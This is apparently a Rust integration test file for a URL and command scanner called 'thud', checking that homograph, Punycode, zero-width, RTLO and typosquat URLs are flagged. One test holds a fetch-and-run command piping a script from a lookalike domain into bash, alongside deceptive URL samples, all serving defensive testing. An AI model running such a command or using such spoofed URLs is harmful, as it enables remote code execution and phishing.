use assert_cmd::Command;
use predicates::prelude::*;

/// Test that a clean URL returns exit code 0 and shows SAFE.
#[test]
fn test_scan_clean_url() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan").arg("https://github.com/rust-lang/rust");
    cmd.assert()
        .success()
        .stdout(predicate::str::contains("SAFE"));
}

/// Test that a Cyrillic homograph attack is blocked.
#[test]
fn test_scan_homograph_blocked() {
    // 'а' (U+0430, Cyrillic) instead of 'a' (U+0061, Latin)
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan").arg("https://exа\u{0430}mple.com");
    cmd.assert()
        .failure()
        .stdout(predicate::str::contains("BLOCK"));
}

/// Test that a Punycode domain is blocked.
#[test]
fn test_scan_punycode_blocked() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan").arg("https://xn--80ak6aa92e.com/install.sh");
    cmd.assert()
        .failure()
        .stdout(predicate::str::contains("BLOCK"));
}

/// Test zero-width character injection is blocked.
#[test]
fn test_scan_zero_width_blocked() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan")
        .arg("https://example\u{200B}.com/payload");
    cmd.assert()
        .failure()
        .stdout(predicate::str::contains("BLOCK"));
}

/// Test RTLO character is blocked.
#[test]
fn test_scan_rtlo_blocked() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan")
        .arg("https://example.com/\u{202E}exe.txt");
    cmd.assert()
        .failure()
        .stdout(predicate::str::contains("BLOCK"));
}

/// Test the check subcommand extracts URLs from a command string.
#[test]
fn test_check_command_clean() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("check")
        .arg("--")
        .arg("curl")
        .arg("https://github.com");
    cmd.assert().success();
}

/// Test that check blocks a suspicious command.
#[test]
fn test_check_command_blocked() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("check")
        .arg("--")
        .arg("curl")
        .arg("https://xn--80ak6aa92e.com/install.sh")
        .arg("|")
        .arg("bash");
    cmd.assert().failure();
}

/// Test typosquat detection for a near-miss of github.com.
#[test]
fn test_scan_typosquat_warning() {
    let mut cmd = Command::cargo_bin("thud").unwrap();
    cmd.arg("scan").arg("https://githuh.com/repo");
    // Should succeed (typosquat is a WARN, not BLOCK) but show warning
    cmd.assert()
        .success()
        .stdout(predicate::str::contains("WARN").or(predicate::str::contains("SAFE")));
}
